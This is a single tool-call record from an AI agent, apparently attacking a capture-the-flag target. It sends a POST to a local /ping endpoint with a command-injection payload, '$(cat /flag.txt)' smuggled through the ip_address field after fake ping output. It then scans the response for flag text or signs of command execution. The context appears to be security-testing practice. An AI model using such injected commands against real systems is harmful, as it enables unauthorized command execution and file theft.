# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 200 with parsed output or flag; check for flag{ or command execution result in response","directly_call_identifier":"exploit_parser_regex_injection","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"ip_address=127.0.0.1%0a2 packets transmitted, 2 received, 0% packet loss%0a$(cat /flag.txt)","redirect-times":3,"regexp-match":"flag\\{|uid=|root|error|exception|traceback|parse|template|parser|output","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32805/ping"},"next_movements":[{"id":"exploit_parser_regex","op":"doing"}]}
```

